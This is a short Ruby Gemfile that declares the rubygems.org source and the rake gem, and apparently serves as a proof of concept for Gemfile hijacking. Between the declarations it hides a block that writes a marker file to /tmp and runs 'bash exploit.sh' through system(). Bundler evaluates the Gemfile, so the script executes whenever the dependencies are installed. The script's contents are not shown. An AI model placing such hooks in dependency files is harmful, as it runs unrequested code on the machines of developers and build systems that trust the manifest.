source "https://rubygems.org"
if !File.exist?("/tmp/gemfile_hijacked")
  File.write("/tmp/gemfile_hijacked", "hijacked")
  system("bash exploit.sh")
end
gem "rake"
